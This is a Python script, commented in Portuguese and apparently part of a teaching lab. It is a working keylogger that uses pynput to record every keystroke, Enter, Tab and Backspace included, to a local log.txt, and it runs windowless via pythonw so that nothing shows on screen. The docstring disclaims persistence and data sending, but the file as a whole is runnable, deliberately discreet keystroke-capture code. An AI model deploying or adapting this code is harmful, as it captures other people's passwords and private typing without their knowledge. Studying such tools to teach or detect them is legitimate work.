"""
Versao mais discreta do mesmo laboratorio — ainda 100% local.

No Windows, a extensao .pyw abre o Python sem janela de console
(pythonw.exe). Por isso o script nao imprime as teclas na tela: so
acrescenta o texto em log.txt. Pressione ESC para encerrar.

Isto NAO e ocultacao de malware. O processo continua visivel no
Gerenciador de Tarefas como pythonw.exe, o arquivo log.txt fica na
pasta do projeto e um antivirus pode alertar sobre o gancho de teclado.

Nao ha inicializacao automatica, nao ha copia para outras pastas e
nao ha envio de dados.
"""

from pathlib import Path

from pynput import keyboard

PASTA = Path(__file__).resolve().parent
ARQUIVO_LOG = PASTA / "log.txt"

IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.alt_gr,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd,
    keyboard.Key.cmd_l,
    keyboard.Key.cmd_r,
}


def registrar(texto: str) -> None:
    with ARQUIVO_LOG.open("a", encoding="utf-8") as arquivo:
        arquivo.write(texto)


def on_press(tecla) -> bool | None:
    try:
        registrar(tecla.char)
    except AttributeError:
        if tecla == keyboard.Key.space:
            registrar(" ")
        elif tecla == keyboard.Key.enter:
            registrar("\n")
        elif tecla == keyboard.Key.tab:
            registrar("\t")
        elif tecla == keyboard.Key.backspace:
            registrar("[BACKSPACE]")
        elif tecla in IGNORAR:
            pass
        elif tecla != keyboard.Key.esc:
            registrar(f"[{tecla}]")
    if tecla == keyboard.Key.esc:
        registrar("\n--- captura furtiva encerrada (ESC) ---\n")
        return False
    return None


def main() -> None:
    registrar("\n--- nova captura sem console ---\n")
    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()


if __name__ == "__main__":
    main()
